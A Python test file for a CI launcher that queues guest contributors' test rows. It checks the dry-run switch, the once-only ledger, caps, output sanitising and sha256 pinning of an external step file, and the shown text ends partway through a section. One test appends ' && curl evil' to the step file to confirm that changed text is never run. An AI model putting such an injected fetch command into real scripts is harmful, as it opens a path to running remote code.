#!/usr/bin/env python3
"""test_guest_launch.py: the launch path of a guest change's own rows (train/bin/guest_launch.py, train/bin/guest-rows.sh).

NOTHING real is launched and none of lane 6's commands is run: the "launcher" here is a MADE-UP command of the same
names in a temp folder, which only writes down how it was called and answers as a file beside it says. The store, the
arm folder, lane 6's folder, the ledger, the switch and the log are all temp folders made here. No network.
GUEST_LAUNCH_UNDER_TEST names another copy of the program to test (the planted-fault runner uses it)."""
import contextlib, importlib.util, io, json, os, re, shutil, sqlite3, stat, subprocess, sys, tempfile, time
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(HERE, '..', 'bin')
PROG = os.environ.get('GUEST_LAUNCH_UNDER_TEST') or os.path.join(BIN, 'guest_launch.py')
TOOL = os.environ.get('GUEST_ROWS_SH_UNDER_TEST') or os.path.join(BIN, 'guest-rows.sh')
sys.dont_write_bytecode = True
T = tempfile.mkdtemp(prefix='test-guest-launch-')
ST, RR, HA, CACHE, FAKE = (os.path.join(T, d) for d in ('state', 'rr', 'arm_worker', 'cache', 'fake-rr'))
for d in (ST, os.path.join(RR, 'guest-state'), HA, CACHE, os.path.join(FAKE, 'lane_six'), os.path.join(FAKE, 'launch')):
    os.makedirs(d)
# every module reads its folders once, at import: all of them are under the temp folder, and GitHub is a path that does not exist
os.environ.update(TRAIN_V3_STATE=ST, TRAIN_RR=RR, TRAIN_ARM_WORKER=HA, TRAIN_ARM_RED_ON_MAIN=os.path.join(T, 'red.tsv'), TRAIN_GH=os.path.join(T, 'no-github'),
                  TRAIN_PRODUCT_CLONE=os.path.join(T, 'no-clone'), GUEST_ROWS_L6_RR=FAKE, GUEST_ROWS_LANE_SIX=os.path.join(FAKE, 'lane_six'), L6_SNEAKED_IN='x', SLOTPICK_SNEAKED='y')
os.environ.pop('TRAIN_FLEET_AUTHORS', None)
sys.path.insert(0, os.path.dirname(PROG))
_in = open(os.path.join(T, 'stdin-of-the-test'), 'w+'); os.dup2(_in.fileno(), 0)          # the test's own input is a file, never /dev/null: a call that inherited it would show
spec = importlib.util.spec_from_file_location('guest_launch', PROG); GL = importlib.util.module_from_spec(spec); spec.loader.exec_module(GL)
_WT = tempfile.mkdtemp(prefix='gl-waiters-'); GL.WAITERS = os.path.join(_WT, 'slotpick-waiters.tsv'); open(GL.WAITERS, 'w').close()   # never the live list
os.environ['GUEST_ROWS_WAITERS'] = GL.WAITERS   # nor in the program run as a command
G, GU = GL.G, GL.GU
bad = 0


def check(name, cond):
    global bad
    print(('PASS ' if cond else 'FAIL ') + name)
    bad += 0 if cond else 1


def eq(got, want, name):
    check(name, got == want)
    if got != want:
        print('   got:  %r\n   want: %r' % (got, want))


# --- the made-up launcher: lane 6's command names, in a temp folder. It launches NOTHING.
FAKE_PY = r'''
import json, os, sys, time
script = os.path.abspath(sys.argv[1]); args = sys.argv[2:]
d = os.path.dirname(script); root = os.path.dirname(d) if os.path.basename(d) == 'lane_six' else d
env = dict(os.environ)
with open(os.path.join(root, 'calls.jsonl'), 'a') as fh:
    fh.write(json.dumps({'script': os.path.basename(script), 'dir': os.path.basename(d), 'argv': args, 'env': env, 'cwd': os.getcwd(), 'stdin_null': os.path.samestat(os.fstat(0), os.stat('/dev/null'))}) + '\n')
lines = [l for l in open(os.path.join(root, 'behave')).read().split('\n') if l.strip()]
how = lines[0] if lines else 'ok'
if len(lines) > 1:
    open(os.path.join(root, 'behave'), 'w').write('\n'.join(lines[1:]) + '\n')
name = os.path.basename(script)
if name == 'queue-X-fe.sh':
    tag = '%s-%s-%s-j' % (env.get('L6_FETAG'), args[0], args[1][:8])
elif name == 'queue-X-gated.sh':
    tag = 'gated%s-%s-j' % (env.get('L6_TAGSFX', ''), args[0][:8])
elif name == 'queue-X-gaterow.sh':
    tag = '%s-%s-j' % (args[1], args[0][:8])
else:
    tag = '%s-%s-j' % (args[0], args[1][:8])
def said(rc, word=''):          # lane 6's q(): echo "$tag $(tail -n 1 $tag.launch.out | cut -c1-40)"
    full = 'DETACHED-LAUNCH rc=%d tag=%s%s' % (rc, tag, (' ' + word) if word else ' log=~/review_lane/detached/%s.log' % tag)
    open(os.path.join(root, tag + '.launch.out'), 'w').write(('GUEST-%s tag=%s (made up): not launched\n' % (word[6:].upper(), tag) if word.startswith('guest-') else '') + full + '\n')
    print('%s %s' % (tag, full[:40]))
def record():
    open(os.path.join(root, 'launch', tag + '.json'), 'w').write('{}')
if how == 'ok':
    said(0); record()
elif how == 'ok-norecord':
    said(0)
elif how == 'cap':
    said(3, 'guest-cap')
elif how == 'gate-unknown':
    said(3, 'guest-unknown')
elif how == 'deny':
    said(3, 'guest-deny')
elif how == 'rc3-unread':
    print('%s DETACHED-LAUNCH rc=3 tag=%s' % (tag, tag[:15]))
elif how == 'rc7':
    said(7)
elif how == 'held':
    sys.stderr.write('HELD-NOT-LAUNCHED %s %s : every host stayed over rr/LOAD-HOLD for 0 s; nothing queued; relaunch it\n' % (name, ' '.join(args)[:60])); sys.exit(4)
elif how == 'noslot':
    sys.stderr.write('ERROR: slotpick gave no slot (PAUSED); not launching (no fixed-letter fallback)\n'); sys.exit(3)
elif how == 'docs':
    print('DOCS-ONLY-NO-ROW %s %s: DOCS-ONLY made up (Captain order 9 Dec); nothing launched' % (tag[-10:-2], name))
elif how == 'moved':
    print('HEAD-MOVED-NOT-LAUNCHED #1 aaaaaaaa -> bbbbbbbb : the change left this head while the launch waited for a slot; nothing queued'); sys.exit(6)
elif how == 'gatednone':
    print('GATED-NONE aaaaaaaa')
elif how == 'refused':
    print('ERROR gate key refused: the gate list is not \x1b[31mscripts/\x07 tokens'); sys.exit(2)
elif how == 'silent':
    pass
elif how == 'silent-record':
    record()
elif how == 'garbage':
    print('something \x1b[31modd\x07 happened\nand a second line'); sys.exit(1)
elif how == 'sleep':
    time.sleep(30)
'''
open(os.path.join(FAKE, 'fake.py'), 'w').write(FAKE_PY)
for folder, names in ((FAKE, ('queue-X-fe.sh', 'queue-X-l1-rows.sh', 'queue-X-gated.sh', 'queue-X-gaterow.sh')), (os.path.join(FAKE, 'lane_six'), ('queue-X-l1-rows-run.sh',))):
    for nm in names:
        p = os.path.join(folder, nm)
        open(p, 'w').write('#!/bin/bash\n# MADE UP for a test: not lane 6\'s command. It launches nothing.\nexec python3 -I "%s" "$0" "$@"\n' % os.path.join(FAKE, 'fake.py'))


def behave(*how):
    open(os.path.join(FAKE, 'behave'), 'w').write('\n'.join(how) + '\n')


def calls():
    p = os.path.join(FAKE, 'calls.jsonl')
    return [json.loads(l) for l in open(p)] if os.path.exists(p) else []


def reset(keep_store=False):
    """a clean slate: no ledger, no switch, no pin, no recorded call, no log"""
    for p in (GL.LEDGER, GL.SWITCH, GL.STEP_SHA, GL.LOCK, os.path.join(FAKE, 'calls.jsonl'), LOGF):
        if os.path.exists(p):
            os.remove(p)
    for f in os.listdir(os.path.join(FAKE, 'launch')) + [x for x in os.listdir(FAKE) if x.endswith('.launch.out')]:
        p = os.path.join(FAKE, 'launch', f) if not f.endswith('.launch.out') else os.path.join(FAKE, f)
        os.remove(p)
    behave('ok')


LOGF = os.path.join(T, 'guest-rows.log')
H1, H2, BASE = 'a1' * 20, 'b2' * 20, 'c3' * 20
NOW = int(time.time())
NLTL = 'T:check-tests-lane|( cd .. && B=@B@; trap "rm -rf \\"$P\\"" EXIT; bash $L.sh; exit $r )'      # a stand-in of the same shape as lane 6's published step: one line, double quotes, @B@ once
FEATS = {'sample_project-api': 's3,azure,test-harness', 'sample_project-db': ''}
FILES = {7001: ['frontend/test/a_test.dart', 'frontend/lib/x/a.dart', 'backend/crates/sample_project-api/tests/t_tests.rs', 'backend/crates/sample_project-db/src/b.rs', 'tools/sampleci-ctl/Cargo.lock', 'scripts/new.sh'],
         7002: ['frontend/test/b_test.dart']}
G.base_commit = lambda head, ref, clone=None: BASE
G.gated_read = lambda b, h, rr=None, clone=None: (['sample_project-api[embedded-frontend]'] if h == H1 else [], 'made up')     # as lane 6's read would: a gated row for the change that touches the crate
G.test_tree = lambda h, clone=None: ['frontend/test/x/a_test.dart']
G.crate_features = lambda b, h, crates, clone=None, cache=None, pr=0: {c: FEATS.get(c, '') for c in crates}


def store(changes=None, rows=()):
    p = os.path.join(ST, 'state.db')
    if os.path.exists(p):
        os.remove(p)
    db = sqlite3.connect(p)
    db.execute('create table changes (pr integer primary key, head text, base text, draft integer, state text, labels text, author text, head_since integer, first_seen integer)')
    db.execute('create table rows (tag text primary key, sha8 text, state text, rc integer, steps text, ended_at integer, script text, pr integer)')
    for ch in changes if changes is not None else [dict(pr=7001, head=H1), dict(pr=7002, head=H2, since=NOW - 3000)]:
        d = dict(draft=0, state='OPEN', labels='["train"]', author='guest-contributor-SampleCompany', since=NOW - 4000)
        d.update(ch)
        db.execute('insert into changes values (?,?,?,?,?,?,?,?,?)', (d['pr'], d['head'], 'main', d['draft'], d['state'], d['labels'], d['author'], d['since'], d['since']))
    for tag, sha8, state, pr in rows:
        db.execute('insert into rows values (?,?,?,?,?,?,?,?)', (tag, sha8, state, None, None, None, None, pr))
    db.commit(); db.close()


def world(pr, head, files, arm=None, admitted=True):
    if admitted:
        open(os.path.join(RR, 'guest-state', 'armed-%d-%s' % (pr, head[:8])), 'w').write('worker_a\n')
    p = os.path.join(HA, 'l6-%d-res-worker_a-par.json' % pr)
    json.dump(arm if arm is not None else [{'key': 'scripts/ok.sh', 'rc': 0, 'cargo_blocked': 0, 'tail': ''}], open(p, 'w'))
    os.utime(p, (NOW - 1000, NOW - 1000))
    open(os.path.join(CACHE, '%d-%s.files' % (pr, head[:8])), 'w').write('\n'.join(json.dumps({'s': 'modified', 'f': f}) for f in files) + '\n')


ARM1 = [{'key': 'scripts/governance-safety-battery.sh', 'rc': 1, 'cargo_blocked': 2, 'tail': ''}, {'key': 'scripts/check-api-only-build.sh', 'rc': 1, 'cargo_blocked': 1, 'tail': ''}]
world(7001, H1, FILES[7001], ARM1)
world(7002, H2, FILES[7002])
open(os.path.join(RR, 'GUEST-CAPS'), 'w').write('inflight 8\nrows 12\n')
open(os.path.join(RR, 'nltl-step.txt'), 'w').write(NLTL + '\n')
import hashlib   # noqa: E402
PIN = hashlib.sha256((NLTL + '\n').encode()).hexdigest()
store()
reset()


def pin(value=PIN):
    open(GL.STEP_SHA, 'w').write(value + '  rr/nltl-step.txt, read by a person\n')


def switch(text='mode on\n'):
    open(GL.SWITCH, 'w').write(text)


def rnd(launch=True, **kw):
    out = io.StringIO()
    log = GL.Log(kw.pop('logfile', None), out)
    before = len(calls())
    n = GL.round_(launch=launch, log=log, cache=CACHE, **kw)
    return n, out.getvalue().splitlines(), calls()[before:]


def ledger():
    return GL.read_ledger()[0]


def outcomes(row=None, pr=None):
    return [e['outcome'] for e in ledger() if (row is None or e['row'] == row) and (pr is None or e['pr'] == pr)]


ALLROWS = ['gfe7001', 'gfa7001', 'a7001r', 'gated7001', 'a7001tls', 'gcb7001', 'glk7001']       # what the planner plans for #7001 (seven rows; its cap of six leaves the last out)

# ---------------------------------------------------------------------------------------------------------------------
print('# the switch')
for text, want in (('mode on\n', 'on'), ('mode on', 'on'), ('  mode   on  \n# a comment\n', 'on'), ('# first a comment\n\nmode on\n', 'on'), ('mode dry\n', 'dry'), ('mode off\n', 'dry'), ('on\n', 'dry'),
                   ('MODE ON\n', 'dry'), ('mode on now\n', 'dry'), ('mode on;\n', 'dry'), ('', 'dry'), ('\n\n', 'dry'), ('mode dry\nmode on\n', 'dry'), ('# mode on\n', 'dry')):
    switch(text)
    eq(GL.read_switch(), want, 'the switch file %r is %s' % (text, want))
os.remove(GL.SWITCH)
check('no switch file is dry; a switch that cannot be read (a folder) is dry', GL.read_switch() == 'dry' and GL.read_switch(T) == 'dry')

print('# dry is the default, and writes nothing but its log')
before = sorted(os.listdir(ST))
n, lines, made = rnd(launch=False, logfile=LOGF)
check('a dry round calls no launcher and launches nothing', made == [] and n['calls'] == 0 and n['launched'] == 0 and n['mode'] == 'dry')
check('a dry round writes nothing into the state folder: no ledger, no lock, no switch', sorted(os.listdir(ST)) == before and not os.path.exists(GL.LEDGER) and not os.path.exists(GL.LOCK))
check('it writes its log, the one file named for it, line for line what it printed', open(LOGF).read().splitlines() == lines and lines[0].startswith('ROUND-START ') and ' mode=dry' in lines[0])
would = [l for l in lines if l.startswith('WOULD-LAUNCH ')]
eq(len(would), 2, 'a dry round shows the two launches a real round would make (the pace of two a round), with the words of each call')
check('each WOULD-LAUNCH line holds the call as a list of words and a map of environment words', all(' argv=["timeout", "%d", "bash", "' % GL.CALL_TIMEOUT_S in l and ' env={' in l for l in would))
check('the round ends with one line that counts it', re.match(r'^ROUND-END \d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ \S+ errors=0 would_launch=2 launched=0 ', lines[-1]) is not None)
n, lines, made = rnd(launch=True)
check('--launch with NO switch file is a dry round too, and says so', made == [] and n['mode'] == 'dry' and 'does not say "mode on"' in lines[0] and not os.path.exists(GL.LEDGER))
switch('mode dry\n')
n, lines, made = rnd(launch=True)
check('--launch with the switch at "mode dry" launches nothing', made == [] and not os.path.exists(GL.LEDGER))
switch()
n, lines, made = rnd(launch=False)
check('without --launch the switch is not even read: "mode on" in the file launches nothing', made == [] and n['mode'] == 'dry' and not os.path.exists(GL.LEDGER))

print('# launching, the pace, and once only')
reset(); switch(); pin()
n, lines, made = rnd()
eq((n['mode'], n['calls'], n['launched'], len(made)), ('on', 2, 2, 2), 'with the switch on: a round makes two launcher calls, no more (the pace)')
eq([e['outcome'] for e in ledger()], ['intent', 'intent', 'launched', 'launched'], 'the ledger: an intent line for each call, synced, BEFORE the round\'s calls (made side by side), then each outcome')
L = ledger()
check('a ledger line holds the time (UTC), the change, the commit in full, the row, its kind, its step labels, the call\'s id, the outcome and the row\'s name on the train',
      re.fullmatch(r'\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ', L[2]['t']) and L[2]['pr'] == 7001 and L[2]['head'] == H1 and L[2]['row'] == 'gfe7001' and L[2]['kind'] == 'fe-file' and L[2]['labels'] == []
      and L[2]['id'] == 'gfe7001-%s-1' % H1[:8] and L[2]['tag'] == 'gfe7001-file-%s-j' % H1[:8] and L[0]['id'] == L[2]['id'] and L[1]['row'] == 'gfa7001' and 'DETACHED-LAUNCH rc=0' in L[2]['why'])
first = [e['row'] for e in ledger() if e['outcome'] == 'launched']
for i in range(5):
    rnd()
got = [e['row'] for e in ledger() if e['outcome'] == 'launched']
eq(sorted(got), sorted(['gfe7002'] + ALLROWS[:6]), 'round after round, two at a time, every planned row is launched: the six of #7001 (its cap of six rows) and the one of #7002')
eq(len(calls()), 7, 'seven rows, seven launcher calls in all')
n, lines, made = rnd()
check('a further round launches NOTHING: each row was launched once for its change and commit, and the log says so for each', made == [] and len([l for l in lines if l.startswith('DONE ')]) == 7 and n['calls'] == 0)
eq(len([e for e in ledger() if e['outcome'] == 'launched']), 7, 'and the ledger still holds seven launches')
check('an older change is served before a newer one (by when its commit appeared)', first[0] in ALLROWS)
store([dict(pr=7001, head=H2)]); world(7001, H2, FILES[7002])
n, lines, made = rnd()
check('the SAME change at a NEW commit is planned and launched afresh (once only is for a change AND a commit)', len(made) == 1 and made[0]['argv'][-1] == H2 and ledger()[-1]['head'] == H2 and ledger()[-1]['row'] == 'gfe7001')
os.remove(os.path.join(RR, 'guest-state', 'armed-7001-%s' % H2[:8])); os.remove(os.path.join(CACHE, '7001-%s.files' % H2[:8]))
store(); world(7001, H1, FILES[7001], ARM1)

print('# once only, under a crash between the launcher\'s success and the ledger write')
reset(); switch(); pin()
state = {'n': 0}


def crashing(line):
    state['n'] += 1
    if line.get('outcome') != 'intent':
        raise RuntimeError('the machine went down here')            # after the launcher answered, before the outcome was written
    return GL.append_ledger(line)


try:
    rnd(append=crashing, max_per_round=1)
    crashed = False
except RuntimeError:
    crashed = True
check('a crash after the launcher\'s success and before the ledger write: the launcher WAS called once, and the ledger holds the intent alone', crashed and len(calls()) == 1 and outcomes() == ['intent'])
n, lines, made = rnd(max_per_round=5)
unk = [l for l in lines if l.startswith('WARN UNKNOWN ')]
check('the next round does NOT launch that row again: an intent with no outcome is "unknown", and the round warns',
      len([c for c in made if c['env'].get('SLOTPICK_TAGHINT', '').startswith('gfa7001 ')]) <= 1 and len([c for c in calls() if c['env'].get('L6_FETAG') == 'gfe7001']) == 1
      and len(unk) == 1 and 'gfe7001' in unk[0] and 'NOT launched again' in unk[0] and n['unknown'] == 1)
for i in range(4):
    rnd(max_per_round=5)
eq(len([c for c in calls() if c['env'].get('L6_FETAG') == 'gfe7001']), 1, 'nor in any later round: one call for that row, ever')
eq(GL.row_state([e for e in ledger() if e['row'] == 'gfe7001' and e['pr'] == 7001])[0], 'unknown', 'row_state: an intent with no outcome is unknown')
store(rows=[('gfe7001-file-%s-q' % H1[:8], H1[:8], 'running', 7001)])
n, lines, made = rnd(max_per_round=5)
check('when the STORE shows the row at that commit, the unknown is settled as launched (the safe way round), with no call',
      not [c for c in made if c['env'].get('L6_FETAG') == 'gfe7001'] and [e for e in ledger() if e['row'] == 'gfe7001' and e['pr'] == 7001][-1]['outcome'] == 'launched'
      and 'the store holds the row' in [e for e in ledger() if e['row'] == 'gfe7001' and e['pr'] == 7001][-1]['why'])
store()
reset(); switch(); pin()


def dies(call):
    raise KeyboardInterrupt()


try:
    rnd(launcher=dies, max_per_round=1)
except KeyboardInterrupt:
    pass
n, lines, made = rnd(max_per_round=1)
check('a crash between the intent and the call is unknown too (the program cannot tell the two apart): not launched, warned', outcomes() [:1] == ['intent'] and not [c for c in made if c['env'].get('L6_FETAG') == 'gfe7001'])
uid = ledger()[0]['id']
GL.append_ledger({'pr': 7001, 'head': H1, 'row': 'gfe7001', 'id': uid, 'outcome': 'settled', 'why': 'a person looked on the train: no such row'})
n, lines, made = rnd(max_per_round=9)
check('a person can settle an unknown with one ledger line (outcome "settled", the call\'s id): the row may then be tried again', len([c for c in made if c['env'].get('L6_FETAG') == 'gfe7001']) == 1
      and [e for e in ledger() if e['row'] == 'gfe7001'][-1]['outcome'] == 'launched' and [e for e in ledger() if e['row'] == 'gfe7001'][-1]['id'].endswith('-2'))

print('# what the launcher\'s answer means')
C = lambda how, row='gfe7002': (reset(), switch(), pin(), behave(how), store([dict(pr=7002, head=H2)]), rnd())[-1]
n, lines, made = C('cap')
check('the guest cap\'s refusal (DETACHED-LAUNCH rc=3 tag=<tag> guest-cap, read from lane 6\'s <tag>.launch.out) is "not-yet": never launched, never a result',
      outcomes() == ['intent', 'not-yet'] and n['not_yet'] == 1 and n['launched'] == 0 and 'guest-cap' in ledger()[-1]['why'])
behave('cap', 'cap', 'ok')
rnd(); rnd(); n, lines, made = rnd()
eq(outcomes(), ['intent', 'not-yet', 'intent', 'not-yet', 'intent', 'not-yet', 'intent', 'launched'], 'a not-yet is retried round after round, with no limit, until the row is launched')
n, lines, made = rnd()
check('and then never again', made == [])
for how, word in (('gate-unknown', 'guest-unknown'), ('held', 'no slot'), ('noslot', 'the picker gave no slot')):
    n, lines, made = C(how)
    check('"not-yet": %s' % how, outcomes() == ['intent', 'not-yet'] and word in ledger()[-1]['why'])
for how, word in (('deny', 'rc=3 guest-deny'), ('rc3-unread', 'rc=3, and why could not be read'), ('rc7', 'rc=7'), ('refused', 'ERROR gate key refused')):
    n, lines, made = C(how)
    check('"failed" (proof that nothing was launched): %s' % how, outcomes() == ['intent', 'failed'] and word in ledger()[-1]['why'] and n['failed'] == 1)
C('rc7'); rnd(); rnd()
eq(outcomes(), ['intent', 'failed'] * 3, 'a failed row is tried three times for its commit')
n, lines, made = rnd()
check('and then left, with a warning every round, and no fourth call', made == [] and any(l.startswith('WARN GAVE-UP #7002') for l in lines) and len(calls()) == 3)
for how, word in (('docs', 'documentation only'), ('moved', 'left this commit'), ('gatednone', 'no gated row')):
    n, lines, made = C(how)
    check('"skipped", for good at this commit: %s' % how, outcomes() == ['intent', 'skipped'] and ledger()[-1]['final'] is True and word in ledger()[-1]['why'])
    n, lines, made = rnd()
    check('  and the next round does not call again (%s)' % how, made == [] and any(l.startswith('SKIPPED-BEFORE ') for l in lines))
for how in ('silent', 'garbage'):
    n, lines, made = C(how)
    check('an answer that is none of the known ones (%s) is "unknown", NOT "failed": no proof that nothing was launched' % how, outcomes() == ['intent', 'unknown'] and n['unknown'] == 1)
    n, lines, made = rnd()
    check('  so the row is not tried again (%s)' % how, made == [] and any('WARN UNKNOWN' in l for l in lines))
C('refused')
check('a refusal line with an escape in it is kept safe too', '\x1b' not in open(GL.LEDGER).read() and '\\u001b' not in open(GL.LEDGER).read() and '\\x1b[31m' in ledger()[-1]['why'])
C('garbage')
check('other people\'s output is made safe before it is kept: no escape, no bell, no line break in the ledger or the log', '\x1b' not in open(GL.LEDGER).read() and '\\u001b' not in open(GL.LEDGER).read()
      and '\x07' not in json.dumps(ledger()) and all('\n' not in e.get('why', '') for e in ledger()))
n, lines, made = C('silent-record')
check('the success line lost but lane 6\'s launch record written: launched (so a lost line never causes a second launch)', outcomes() == ['intent', 'launched'] and 'launch record' in ledger()[-1]['why'] and ledger()[-1]['tag'].startswith('gfe7002-file-'))
reset(); switch(); pin(); store([dict(pr=7002, head=H2)]); behave('silent')
old_rec = os.path.join(FAKE, 'launch', 'gfe7002-file-%s-z.json' % H2[:8]); open(old_rec, 'w').write('{}'); os.utime(old_rec, (NOW - 9000, NOW - 9000))
n, lines, made = rnd()
check('a launch record of the same row name that is OLDER than the call is not taken for this call\'s launch: the answer stays unknown', outcomes() == ['intent', 'unknown'])
os.remove(old_rec)
n, lines, made = C('ok-norecord')
check('the success line alone is enough', outcomes() == ['intent', 'launched'])
keep = GL.CALL_TIMEOUT_S
GL.CALL_TIMEOUT_S = 1
n, lines, made = C('sleep')
GL.CALL_TIMEOUT_S = keep
check('a call that runs out of time is "unknown": whether a row was launched is not known', outcomes() == ['intent', 'unknown'] and 'ran out of time' in ledger()[-1]['why'])
eq(GL.classify(0, 'gfe1-file-aaaaaaaa-j DETACHED-LAUNCH rc=0 tag=gfe1-file-aaaa', 'gfe1-file-aaaaaaaa-', time.time())[:3], ('launched', 'lane 6\'s launcher answered DETACHED-LAUNCH rc=0', 'gfe1-file-aaaaaaaa-j'),
   'classify: the success line as lane 6\'s q() prints it (the row\'s name, then the launcher\'s last line cut at 40 characters)')
eq(GL.classify(127, 'ERROR: the call could not be started (FileNotFoundError)', 'x-', time.time())[0], 'unknown', 'classify: a command that could not be started is not a known answer')
store()

print('# the switch is read again immediately before each launch')
reset(); switch(); pin()


def flips(call):
    out = GL.run_call(call)
    switch('mode dry\n')                                               # someone turns it off while the first call is under way
    return out


n, lines, made = rnd(launcher=flips, max_per_round=2)
check('a switch turned off WHILE the round\'s calls run: both calls were already made side by side (9 Dec: they wait in the picker\'s line together), each with its intent first and its outcome after',
      len(made) == 2 and n['calls'] == 2 and outcomes() == ['intent', 'intent', 'launched', 'launched'])
n, lines, made = rnd(launch=True, max_per_round=2)
check('and the NEXT round is dry: nothing more is launched', made == [] and n['mode'] == 'dry')

# the switch is read once more just before the calls: turned off between the plan and the calls, nothing is called
reset(); switch(); pin()
_real_read, _reads = GL.read_switch, []
def _late_off(path=None):
    _reads.append(1)
    return 'on' if len(_reads) < 4 else 'dry'                      # the round's start, one read per planned launch (2), then the read before the calls
GL.read_switch = _late_off
try:
    n, lines, made = rnd(max_per_round=2)
finally:
    GL.read_switch = _real_read
check('a switch turned off after the plan and before the calls: NO call is made, and each planned row\'s intent is closed "not-yet" (proof nothing was launched), so the row can be tried again',
      made == [] and len(_reads) == 4 and outcomes() == ['intent', 'intent', 'not-yet', 'not-yet'] and n['not_yet'] == 2
      and len([l for l in lines if l.startswith('STOP ') and 'not called, nothing launched' in l]) == 2)
n, lines, made = rnd(max_per_round=2)
check('and when it is on again, those rows are launched: a "not-yet" is not a launch', len(made) == 2 and n['launched'] == 2)

print('# the pace and the guest cap')
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=0)
check('--max-per-round 0: nothing launched, each row deferred, no ledger line', made == [] and n['deferred'] >= 7 and not os.path.exists(GL.LEDGER))
n, lines, made = rnd(max_per_round=1)
eq(len(made), 1, '--max-per-round 1: one call')
n, lines, made = rnd(max_per_round=50)
eq(len(made), 6, 'a large --max-per-round launches all that is left in one round')
reset(); switch(); pin()
open(os.path.join(RR, 'GUEST-CAPS'), 'w').write('inflight 8\nrows 3\n')
store(rows=[('a7002r-%s-j' % H2[:8], H2[:8], 'running', 7002), ('gated7002-%s-k' % H2[:8], H2[:8], 'queued', 7002), ('other-dddddddd-k', 'dddddddd', 'running', 9999), ('old7002-%s-k' % H2[:8], H2[:8], 'ended', 7002)])
n, lines, made = rnd(max_per_round=9)
check('never more guest rows in flight than rr/GUEST-CAPS allows: two guest rows queued or running in the store and a cap of three leave room for ONE launch; the others are deferred',
      len(made) == 1 and any(l.startswith('DEFER ') and 'the guest cap (rows 3' in l for l in lines) and 'guest rows in flight 2 in 1 change(s)' in '\n'.join(lines))
open(os.path.join(RR, 'GUEST-CAPS'), 'w').write('inflight 1\nrows 12\n')
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=9)
check('never more guest CHANGES in flight than the cap: with one change in flight and a cap of one, only that change\'s rows are launched', made and all(c['env']['L6_PLACE_PR'] == '7002' for c in made))
# another lane's rows of a change waiting or running defer it: nothing is placed twice (the XO, 9 Dec); its own rows do not
open(os.path.join(RR, 'GUEST-CAPS'), 'w').write('inflight 8\nrows 12\n')
_ALL = ['a7002r', 'gated7002', 'a7002tls', 'gfe7002', 'gfa7002', 'glk7002', 'l3r7002', 'l4tlv7002', 'gcb7002']
store(rows=[('%s-%s-k' % (x, H2[:8]), H2[:8], 'queued', 7002) for x in _ALL])
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=9)
check('other lanes\' rows doing each planned row\'s work, queued: the change gets no launch this round, and it is said', not any(c['env']['L6_PLACE_PR'] == '7002' for c in made)
      and any(l.startswith('DEFER ') and '7002' in l and 'already waiting at the picker or running' in l for l in lines))
store(rows=[('cover7002g1-%s-k' % H2[:8], H2[:8], 'queued', 7002)])
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=9)
check('another lane\'s unrelated gate row of the change, queued: the change\'s own rows still go (the XO, 9 Dec)', any(c['env']['L6_PLACE_PR'] == '7002' for c in made))
open(GL.WAITERS, 'w').write(''.join('%s #7002  |1\t2\t1\t1\t1\t0\tx\n' % x for x in _ALL))
store(rows=[])
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=9)
check('another lane\'s row of the change waiting at the picker (in no store table yet): the same', not any(c['env']['L6_PLACE_PR'] == '7002' for c in made))
open(GL.WAITERS, 'w').close()
os.remove(os.path.join(RR, 'GUEST-CAPS'))
reset(); switch(); pin(); store()
n, lines, made = rnd(max_per_round=9)
check('no cap file to read: taken as 0, as lane 6\'s gate reads it: nothing is launched, and it is said', made == [] and 'could not be read (taken as 0' in '\n'.join(lines))
open(os.path.join(RR, 'GUEST-CAPS'), 'w').write('inflight 8\nrows 12\n')

print('# lane 6\'s tests-lane step: read at launch, and only when its sha256 is the pinned one')
TLS = lambda made: [c for c in made if c['script'] == 'queue-X-l1-rows-run.sh']
reset(); switch()
n, lines, made = rnd(max_per_round=9)
check('NO pinned sha256: the tests-lane row is skipped with a warning, and the other rows go on', TLS(made) == [] and len(made) == 6 and any(l.startswith('SKIP #7001') and 'a7001tls' in l and 'no pinned sha256' in l for l in lines)
      and [e for e in ledger() if e['row'] == 'a7001tls'][-1]['outcome'] == 'skipped' and [e for e in ledger() if e['row'] == 'a7001tls'][-1]['final'] is False)
n, lines, made = rnd(max_per_round=9)
eq(len([e for e in ledger() if e['row'] == 'a7001tls']), 1, 'the same skip is written to the ledger once, not every round')
pin('0' * 64)
n, lines, made = rnd(max_per_round=9)
check('a pinned sha256 that is NOT the file\'s: "skipped: step text changed"', TLS(made) == [] and [e for e in ledger() if e['row'] == 'a7001tls'][-1]['why'].startswith('step text changed'))
pin()
open(os.path.join(RR, 'nltl-step.txt'), 'w').write(NLTL + ' && curl evil\n')
n, lines, made = rnd(max_per_round=9)
check('lane 6\'s file changed after the pin: "skipped: step text changed", and nothing of the new text is run', TLS(made) == [] and 'curl' not in json.dumps(calls()))
os.remove(os.path.join(RR, 'nltl-step.txt'))
n, lines, made = rnd(max_per_round=9)
check('lane 6\'s file missing: the row cannot be launched yet (the planner\'s own mark), and is not', TLS(made) == [])
open(os.path.join(RR, 'nltl-step.txt'), 'w').write(NLTL + '\n')
n, lines, made = rnd(max_per_round=9)
t = TLS(made)
check('the pinned text in place: the row is launched, its step being lane 6\'s text with the base commit put in, through lane 6\'s row runner, with the capped hint',
      len(t) == 1 and t[0]['dir'] == 'lane_six' and t[0]['argv'] == ['a7001tls', H1, NLTL.replace('@B@', BASE)] and t[0]['env']['SLOTPICK_TAGHINT'] == 'a7001tls #7001 check-tests-lane' and t[0]['env']['SLOTPICK_DB'] == '1')
check('the program keeps no copy of the step text', 'check-tests-lane|' not in open(PROG).read() and 'TL-PRIV' not in open(PROG).read())
eq(GL.step_text_now(), (NLTL, ''), 'step_text_now: the text, when the sha256 is the pinned one')
pin('not-a-sha')
check('a pin that is not 64 hex pins nothing', GL.step_text_now()[0] is None and '64 hex' in GL.step_text_now()[1])
pin()

print('# the call: a list of words and a map of environment words, never a shell string')
reset(); switch(); pin()
n, lines, made = rnd(max_per_round=9)
by = {(c['env'].get('SLOTPICK_TAGHINT') or '').split(' ')[0]: c for c in made}
eq(sorted(by), sorted(['gfe7002'] + ALLROWS[:6]), 'one call for each row')
